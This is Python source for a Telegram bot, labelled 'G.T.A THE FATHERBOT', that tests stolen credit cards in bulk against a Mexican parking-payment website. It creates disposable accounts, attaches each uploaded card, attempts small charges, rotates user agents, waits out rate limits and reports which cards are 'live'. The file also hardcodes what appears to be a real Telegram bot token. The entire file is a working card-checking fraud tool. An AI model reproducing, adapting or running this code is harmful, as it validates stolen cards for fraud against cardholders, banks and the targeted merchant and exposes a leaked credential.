import json
import logging
import os
import random
import re
import string
import time
import traceback
import urllib.parse

import requests
import telebot

BOT_TOKEN = os.getenv(
    "BOT_TOKEN", "8683769348:AAHfqc_ZRJj_tfALTGt3uMBDoiZeuoYK-OY"
).strip()

DOMAIN = "https://park.inde.com.mx"
MAX_INTENTOS_POR_TARJETA = 1
RATE_LIMIT_EXTRA_SEG = 15
MIN_RATE_LIMIT_WAIT = 68

logging.basicConfig(
    level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

BIN_PREFIXES = {
    "557910": "BANCO SANTANDER MEXICO DEBIT 🇲🇽",
    "520416": "BANCO SANTANDER MEXICO 🇲🇽",
    "415231": "BBVA MEXICO DEBIT 🇲🇽",
    "491566": "BBVA MEXICO CREDIT 🇲🇽",
    "526794": "BANORTE MEXICO 🇲🇽",
    "476696": "BANORTE MEXICO 🇲🇽",
    "549113": "CITIBANAMEX MEXICO 🇲🇽",
    "402762": "CITIBANAMEX MEXICO 🇲🇽",
    "518534": "SCOTIABANK MEXICO 🇲🇽",
    "449854": "HSBC MEXICO 🇲🇽",
    "521052": "NU MEXICO CREDIT 🇲🇽",
    "530691": "NU MEXICO CREDIT 🇲🇽",
    "557907": "SPIN BY OXXO DEBIT 🇲🇽",
}

_UA_POOL = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; SM-A536B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
]


def detectar_banco_por_bin(tarjeta_raw):
    digitos = re.sub(r"\D", "", str(tarjeta_raw or ""))
    if len(digitos) < 6:
        return "BANCO NO IDENTIFICADO 🇲🇽"
    for longitud in (8, 6):
        prefijo = digitos[:longitud]
        if prefijo in BIN_PREFIXES:
            return BIN_PREFIXES[prefijo]
    if digitos.startswith("4"):
        return "VISA CARD 🇲🇽"
    if digitos[:2] in ("51", "52", "53", "54", "55") or (
        len(digitos) >= 4 and 2221 <= int(digitos[:4]) <= 2720
    ):
        return "MASTERCARD 🇲🇽"
    if digitos.startswith(("34", "37")):
        return "AMERICAN EXPRESS 🇲🇽"
    return "BANCO NO IDENTIFICADO 🇲🇽"


def calcular_espera_429(texto_respuesta):
    match = re.search(r"(\d+)\s*seg", str(texto_respuesta or ""), flags=re.IGNORECASE)
    base = int(match.group(1)) if match else 0
    return max(MIN_RATE_LIMIT_WAIT, base + RATE_LIMIT_EXTRA_SEG)


def _fresh_xsrf(session):
    raw = session.cookies.get("XSRF-TOKEN", "")
    return urllib.parse.unquote(raw) if raw else ""


def _xhr_headers(session, ua, referer=DOMAIN, extra=None):
    h = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "X-Requested-With": "XMLHttpRequest",
        "X-XSRF-TOKEN": _fresh_xsrf(session),
        "Referer": referer,
    }
    if extra:
        h.update(extra)
    return h


def _extraer_texto_util(texto_o_json):
    if isinstance(texto_o_json, dict):
        for key in ("message", "error", "detail", "status_message"):
            val = texto_o_json.get(key)
            if isinstance(val, str) and val.strip():
                return re.sub(r"\s+", " ", val).strip()[:160]
        errs = texto_o_json.get("errors")
        if isinstance(errs, dict) and errs:
            partes = []
            for k, v in list(errs.items())[:3]:
                if isinstance(v, list) and v:
                    partes.append(f"{k}: {str(v[0])[:60]}")
                else:
                    partes.append(f"{k}: {str(v)[:60]}")
            return " | ".join(partes)[:160]
        return json.dumps(texto_o_json, ensure_ascii=False)[:160]

    raw = str(texto_o_json or "").strip()
    if not raw:
        return ""
    if raw.startswith("{"):
        try:
            return _extraer_texto_util(json.loads(raw))
        except Exception:
            pass

    # Si viene HTML, extraer título o texto legible sin etiquetas
    title_match = re.search(r"<title[^>]*>(.*?)</title>", raw, flags=re.IGNORECASE | re.DOTALL)
    sin_tags = re.sub(r"<script[^>]*>.*?</script>", " ", raw, flags=re.IGNORECASE | re.DOTALL)
    sin_tags = re.sub(r"<style[^>]*>.*?</style>", " ", sin_tags, flags=re.IGNORECASE | re.DOTALL)
    sin_tags = re.sub(r"<[^>]+>", " ", sin_tags)
    limpio = re.sub(r"\s+", " ", sin_tags).strip()

    for pista in (
        r"(declin\w*[^.;\n]{0,90})",
        r"(rechaz\w*[^.;\n]{0,90})",
        r"(invalid\w*[^.;\n]{0,90})",
        r"(insufficient\w*[^.;\n]{0,90})",
        r"(fondos[^.;\n]{0,90})",
        r"(error[^.;\n]{0,90})",
        r"(card[^.;\n]{0,90})",
    ):
        m = re.search(pista, limpio, flags=re.IGNORECASE)
        if m and "redirecting to" not in m.group(1).lower():
            return m.group(1).strip()[:160]

    if limpio and not limpio.lower().startswith("redirecting to"):
        return limpio[:160]
    if title_match:
        return re.sub(r"\s+", " ", title_match.group(1)).strip()[:160]
    return ""


def _seguir_y_capturar(session, resp, ua, referer):
    """Sigue redirecciones 302 para capturar el cuerpo real de destino y la ruta final."""
    loc = resp.headers.get("Location", "")
    final_url = resp.url
    body_text = resp.text or ""
    status_final = resp.status_code

    hops = 0
    cur_resp = resp
    while cur_resp.status_code in (301, 302, 303, 307, 308) and hops < 4:
        next_loc = cur_resp.headers.get("Location")
        if not next_loc:
            break
        target_url = urllib.parse.urljoin(cur_resp.url, next_loc)
        hops += 1
        try:
            cur_resp = session.get(
                target_url,
                headers={
                    "User-Agent": ua,
                    "Accept": "application/json, text/html, */*",
                    "Referer": referer,
                },
                allow_redirects=False,
                timeout=20,
            )
            status_final = cur_resp.status_code
            final_url = cur_resp.url
            body_text = cur_resp.text or ""
        except Exception:
            break

    detalle = _extraer_texto_util(body_text)
    return {
        "initial_status": resp.status_code,
        "location": loc,
        "final_status": status_final,
        "final_url": final_url,
        "detalle": detalle,
        "body": body_text,
    }


class ParkingRunner:
    def __init__(self, domain=DOMAIN, timeout=25):
        self.domain = domain.rstrip("/")
        self.timeout = timeout

    def _gen_usuario(self):
        sufijo = "".join(
            random.choice(string.ascii_lowercase + string.digits)
            for _ in range(9)
        )
        return {
            "name": f"Usuario Test {random.randint(100, 999)}",
            "email": f"user_{sufijo}@gmail.com",
            "password": "TestPass123!",
        }

    def _leer_wallet(self, session, ua):
        try:
            r_w = session.get(
                f"{self.domain}/api/wallet",
                headers=_xhr_headers(session, ua, f"{self.domain}/balance"),
                timeout=20,
            )
            if r_w.status_code == 200 and r_w.text.strip().startswith("{"):
                parsed = r_w.json()
                wd = parsed.get("data") if isinstance(parsed, dict) else {}
                if not isinstance(wd, dict):
                    wd = {}
                bal = 0.0
                for k in ("balance", "current_balance", "available_balance"):
                    if wd.get(k) is not None:
                        try:
                            bal = float(str(wd.get(k)).replace("$", "").replace(",", ""))
                            break
                        except Exception:
                            pass
                methods = wd.get("access_methods") or []
                pmid = None
                if isinstance(methods, list) and methods:
                    latest = max(
                        [m for m in methods if isinstance(m, dict) and "id" in m],
                        key=lambda x: x.get("id", 0),
                        default=None,
                    )
                    if latest is not None:
                        pmid = str(latest["id"])
                return bal, pmid, len(methods) if isinstance(methods, list) else 0
        except Exception as ex:
            logger.warning("Error leyendo /api/wallet: %s", ex)
        return 0.0, None, 0

    def procesar_tarjeta(
        self, carta, mes, ano, cvv, amount=50, modo="charge"
    ):
        banco = detectar_banco_por_bin(carta)
        ini = time.time()
        session = requests.Session()
        ua = random.choice(_UA_POOL)
        intentos = 0
        num_limpio = re.sub(r"\D", "", str(carta or ""))
        tag = f"[parking:{num_limpio[-4:] if num_limpio else '????'}]"

        try:
            try:
                session.get(self.domain, headers={"User-Agent": ua}, timeout=15)
            except Exception:
                pass

            usuario = self._gen_usuario()

            # 1. REGISTER
            reg_payload = {
                "name": usuario["name"],
                "email": usuario["email"],
                "password": usuario["password"],
                "password_confirmation": usuario["password"],
                "terms": "on",
            }
            try:
                r_reg = session.post(
                    f"{self.domain}/register",
                    data=reg_payload,
                    headers=_xhr_headers(session, ua, f"{self.domain}/register"),
                    timeout=30,
                )
                logger.info("%s /register -> status=%s", tag, r_reg.status_code)
            except Exception as e:
                logger.warning("%s register error: %s\n%s", tag, e, traceback.format_exc())

            # 2. LOGIN
            try:
                session.get(f"{self.domain}/login", headers={"User-Agent": ua}, timeout=15)
                r_login = session.post(
                    f"{self.domain}/login",
                    data={
                        "email": usuario["email"],
                        "password": usuario["password"],
                        "rememberMe": "on",
                    },
                    headers=_xhr_headers(session, ua, f"{self.domain}/login"),
                    timeout=30,
                )
                logger.info("%s /login -> status=%s", tag, r_login.status_code)
            except Exception as e:
                logger.warning("%s login error: %s", tag, e)

            bal_antes, _, _ = self._leer_wallet(session, ua)

            # 3. CREATE ACCESS METHOD (type='qr')
            try:
                session.get(
                    f"{self.domain}/access-methods/create",
                    headers={"User-Agent": ua},
                    timeout=15,
                )
            except Exception:
                pass

            ano_str = re.sub(r"\D", "", str(ano or ""))
            yy = ano_str[-2:].zfill(2) if len(ano_str) >= 2 else "30"

            card_payload = {
                "name": f"MC {num_limpio[-4:]}",
                "type": "qr",
                "number": num_limpio,
                "exp_month": int(str(mes or "1").strip()),
                "exp_year": int(yy),
                "cvc": str(cvv or "").strip(),
            }

            r_am = session.post(
                f"{self.domain}/access-methods",
                json=card_payload,
                allow_redirects=False,
                headers=_xhr_headers(session, ua, f"{self.domain}/access-methods/create"),
                timeout=30,
            )
            am_info = _seguir_y_capturar(
                session, r_am, ua, f"{self.domain}/access-methods/create"
            )
            bal_post_am, pmid, n_methods = self._leer_wallet(session, ua)

            logger.info(
                "%s /access-methods -> st=%s loc=%s final_st=%s pmid=%s det=%s",
                tag,
                am_info["initial_status"],
                am_info["location"] or "-",
                am_info["final_status"],
                pmid,
                am_info["detalle"] or "-",
            )

            if modo == "auth" or int(amount or 0) == 0:
                asociado = pmid is not None or am_info["initial_status"] in (200, 201)
                if asociado:
                    return {
                        "estado_oper": "auth_live",
                        "mensaje_servicio": (
                            f"Método QR asociado (pmid={pmid}, total={n_methods})"
                            if pmid
                            else (am_info["detalle"] or f"HTTP {am_info['initial_status']}")
                        ),
                        "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                        "monto": 0,
                        "modo": "auth",
                        "banco": banco,
                        "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                    }
                es_rechazo = am_info["initial_status"] == 422 or any(
                    w in (am_info["detalle"] or "").lower()
                    for w in ("declin", "rechaz", "invalid", "error", "card")
                )
                return {
                    "estado_oper": "declined" if es_rechazo else "failed",
                    "mensaje_servicio": (
                        am_info["detalle"]
                        or f"No se asoció método (HTTP {am_info['initial_status']} -> {am_info['location'] or 'sin Location'})"
                    )[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": 0,
                    "modo": "auth",
                    "banco": banco,
                    "intentos_usados": MAX_INTENTOS_POR_TARJETA,
                }

            # 4. CHARGE via POST /balance
            try:
                session.get(f"{self.domain}/balance", headers={"User-Agent": ua}, timeout=15)
            except Exception:
                pass

            charge_payload = {
                "amount": str(amount),
                "payment_method_id": pmid or "",
            }

            while True:
                intentos += 1
                r_charge = session.post(
                    f"{self.domain}/balance",
                    json=charge_payload,
                    allow_redirects=False,
                    headers=_xhr_headers(session, ua, f"{self.domain}/balance"),
                    timeout=60,
                )
                ch_info = _seguir_y_capturar(
                    session, r_charge, ua, f"{self.domain}/balance"
                )
                logger.info(
                    "%s /balance -> st=%s loc=%s final_st=%s det=%s",
                    tag,
                    ch_info["initial_status"],
                    ch_info["location"] or "-",
                    ch_info["final_status"],
                    ch_info["detalle"] or "-",
                )

                if ch_info["initial_status"] == 429 and intentos <= 2:
                    espera = calcular_espera_429(ch_info["body"])
                    logger.warning(
                        "%s HTTP 429 en /balance; esperando %ss...",
                        tag,
                        espera,
                    )
                    time.sleep(espera)
                    continue

                break

            bal_despues, _, _ = self._leer_wallet(session, ua)
            delta_bal = bal_despues - max(bal_antes, bal_post_am)
            det_lower = (ch_info["detalle"] or "").lower()

            if bal_despues >= float(amount) or delta_bal >= float(amount) - 0.01 or any(
                w in det_lower for w in ("success", "exitoso", "succeeded", "aprobado")
            ):
                return {
                    "estado_oper": "charged_live",
                    "mensaje_servicio": (
                        ch_info["detalle"]
                        or f"Cargo confirmado ${amount} MXN (saldo: ${bal_despues:.2f})"
                    )[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            if ch_info["initial_status"] == 422 or any(
                w in det_lower
                for w in (
                    "declin",
                    "rechaz",
                    "insufficient",
                    "fondos",
                    "invalid",
                    "expired",
                    "incorrect",
                )
            ):
                return {
                    "estado_oper": "declined",
                    "mensaje_servicio": (
                        ch_info["detalle"]
                        or f"Rechazada en /balance (HTTP {ch_info['initial_status']})"
                    )[:150],
                    "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                    "monto": amount,
                    "modo": modo,
                    "banco": banco,
                    "intentos_usados": intentos,
                }

            # Diagnóstico real y claro de por qué no subió el saldo
            if ch_info["detalle"]:
                motivo_real = ch_info["detalle"]
            elif not pmid:
                motivo_real = (
                    f"Sin pmid tras /access-methods (HTTP {am_info['initial_status']}"
                    f"{' -> ' + am_info['location'] if am_info['location'] else ''})"
                )
            elif ch_info["initial_status"] in (301, 302, 303, 307, 308):
                dest = ch_info["location"] or ch_info["final_url"]
                motivo_real = (
                    f"Redirige {ch_info['initial_status']} a {dest} sin acreditar saldo (${bal_despues:.2f})"
                )
            else:
                motivo_real = (
                    f"HTTP {ch_info['initial_status']} sin cambio de saldo (${bal_despues:.2f})"
                )

            return {
                "estado_oper": "failed",
                "mensaje_servicio": str(motivo_real)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": amount,
                "modo": modo,
                "banco": banco,
                "intentos_usados": intentos,
            }

        except Exception as ex:
            logger.exception("%s Error en intento HTTP Parking", tag)
            return {
                "estado_oper": "failed",
                "mensaje_servicio": str(ex)[:150],
                "tiempo_real_duran": f"{time.time() - ini:05.2f}",
                "monto": amount,
                "modo": modo,
                "banco": banco,
                "intentos_usados": max(intentos, MAX_INTENTOS_POR_TARJETA),
            }
        finally:
            session.close()

    def iter_tarjetas(self, txt_cuerpo_raw, amount=50, modo="charge"):
        lineas = [
            l.strip() for l in (txt_cuerpo_raw or "").splitlines() if l.strip()
        ]
        for linea in lineas:
            partes = linea.split("|") if "|" in linea else linea.split(",")
            if len(partes) < 4:
                continue
            num, mes, ano, cvc = [p.strip() for p in partes[:4]]
            res = self.procesar_tarjeta(
                num,
                mes,
                ano,
                cvc,
                amount=amount,
                modo=modo,
            )
            res["origLine"] = linea
            yield res


user_selected_action = {}
runner = ParkingRunner(domain=DOMAIN)
app_telebot = telebot.TeleBot(BOT_TOKEN)


def construir_salida_grafica(detalles, etiqueta_origen):
    modo = detalles.get("modo", "charge")
    estado = detalles.get("estado_oper", "failed")
    if estado == "charged_live":
        emoji = "🟢"
        status_text = "LIVE CHARGED"
        estado_label = "CHARGED LIVE"
    elif estado == "auth_live":
        emoji = "🟡"
        status_text = "AUTH / METHOD OK"
        estado_label = "AUTH LIVE"
    elif estado == "declined":
        emoji = "🔴"
        status_text = "CARD DECLINED"
        estado_label = "DECLINED"
    else:
        emoji = "🔴"
        status_text = "AUTH FAILED" if modo == "auth" else "CHARGE FAILED"
        estado_label = "FAILED"

    importe_txt = f"${detalles.get('monto', 50)} MXN"
    banco = detalles.get("banco") or detectar_banco_por_bin(etiqueta_origen)
    msg = str(detalles.get("mensaje_servicio", "")).replace('"', "")
    tiempo = detalles.get("tiempo_real_duran", "00.00")
    intentos = detalles.get("intentos_usados", MAX_INTENTOS_POR_TARJETA)

    return f"""{emoji} TRANSACCIÓN · {status_text}
━━━━━━━━━━━━━━━━━━━━━━

💳 Tarjeta: {etiqueta_origen}
💰 Importe: {importe_txt}
🏦 Banco: {banco}
🌐 Gateway: PARKING (QR · {intentos} intento{"s" if intentos != 1 else ""})
⏰ Tiempo: {tiempo} s
📡 Estado: {estado_label}
📇 Respuesta: {msg}

━━━━━━━━━━━━━━━━━━━━━━
   🗯 G.T.A THE FATHERBOT 🗯"""


@app_telebot.message_handler(commands=["start"])
def saludar_inicio(message):
    markup = telebot.types.ReplyKeyboardMarkup(
        resize_keyboard=True, row_width=2
    )
    markup.add(
        telebot.types.KeyboardButton("🅿️ Parking $50 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $100 MXN"),
        telebot.types.KeyboardButton("🅿️ Parking $200 MXN"),
        telebot.types.KeyboardButton("🔑 Auth / Asociar ($0)"),
    )
    app_telebot.reply_to(
        message,
        (
            "Parking Runner (1 intento por tarjeta)\n"
            "Comandos: /park [monto] | /auth\n"
            "O selecciona una opción:"
        ),
        reply_markup=markup,
    )


@app_telebot.message_handler(commands=["park"])
def comando_park(message):
    partes = (message.text or "").split()
    monto = 50
    if len(partes) >= 2:
        try:
            val = int(float(partes[1]))
            if val > 0:
                monto = val
        except ValueError:
            pass
    user_selected_action[message.chat.id] = ("charge", monto)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo=charge, monto=${monto} MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(commands=["auth"])
def comando_auth(message):
    user_selected_action[message.chat.id] = ("auth", 0)
    app_telebot.send_message(
        message.chat.id,
        "Mándame el archivo .txt o texto con tarjetas para PARKING (modo=auth, $0 MXN, 1 intento por tarjeta).",
    )


@app_telebot.message_handler(
    func=lambda m: m.text
    in [
        "🅿️ Parking $50 MXN",
        "🅿️ Parking $100 MXN",
        "🅿️ Parking $200 MXN",
        "🔑 Auth / Asociar ($0)",
    ]
)
def manejar_botones(message):
    mapa = {
        "🅿️ Parking $50 MXN": ("charge", 50),
        "🅿️ Parking $100 MXN": ("charge", 100),
        "🅿️ Parking $200 MXN": ("charge", 200),
        "🔑 Auth / Asociar ($0)": ("auth", 0),
    }
    modo, amount = mapa[message.text]
    user_selected_action[message.chat.id] = (modo, amount)
    app_telebot.send_message(
        message.chat.id,
        f"Mándame el archivo .txt o texto con tarjetas para PARKING (modo={modo}, monto=${amount} MXN, 1 intento por tarjeta).",
    )


def ejecutar_lote(message, contenido, modo, amount):
    lineas = [l for l in (contenido or "").splitlines() if l.strip()]
    app_telebot.send_message(
        message.chat.id,
        f"Procesando {len(lineas)} tarjetas en PARKING (${amount} MXN · 1 intento por tarjeta)... ⚡",
    )
    for res in runner.iter_tarjetas(contenido, amount=amount, modo=modo):
        try:
            app_telebot.send_message(
                message.chat.id,
                construir_salida_grafica(res, res.get("origLine", "")),
            )
        except Exception as exc:
            logger.warning("No se pudo enviar resultado al chat: %s", exc)


@app_telebot.message_handler(func=lambda m: m.document is not None)
def manejar_doc(message):
    info = app_telebot.get_file(message.document.file_id)
    data = app_telebot.download_file(info.file_path)
    contenido = data.decode("utf-8", errors="ignore")
    modo, amount = user_selected_action.pop(
        message.chat.id, ("charge", 50)
    )
    ejecutar_lote(message, contenido, modo, amount)


@app_telebot.message_handler(func=lambda m: bool(m.text))
def manejar_texto(message):
    if message.chat.id not in user_selected_action:
        return
    modo, amount = user_selected_action.pop(message.chat.id)
    ejecutar_lote(message, message.text, modo, amount)


if __name__ == "__main__":
    while True:
        try:
            app_telebot.remove_webhook()
        except Exception as exc:
            logger.warning("No se pudo limpiar webhook al iniciar: %s", exc)

        try:
            app_telebot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as exc:
            err_str = str(exc)
            logger.error("Error en polling de Telegram: %s", err_str)
            if "409" in err_str or "Conflict" in err_str:
                time.sleep(15)
            else:
                time.sleep(5)
